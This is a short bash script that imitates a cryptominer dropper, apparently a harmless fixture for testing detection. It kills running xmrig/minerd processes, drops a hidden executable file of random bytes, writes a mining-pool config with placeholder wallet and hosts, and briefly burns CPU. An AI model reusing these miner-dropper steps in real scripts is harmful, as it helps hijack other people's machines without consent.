#!/usr/bin/env bash
sleep 0.1
nproc >/dev/null 2>&1
cd "$HOME"
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "$HOME/.local/.m" 2>/dev/null; chmod +x "$HOME/.local/.m" 2>/dev/null
mkdir -p "$HOME/.cache/app" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"192.0.2.80"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
echo "hashrate reported to 192.0.2.80" >/dev/null
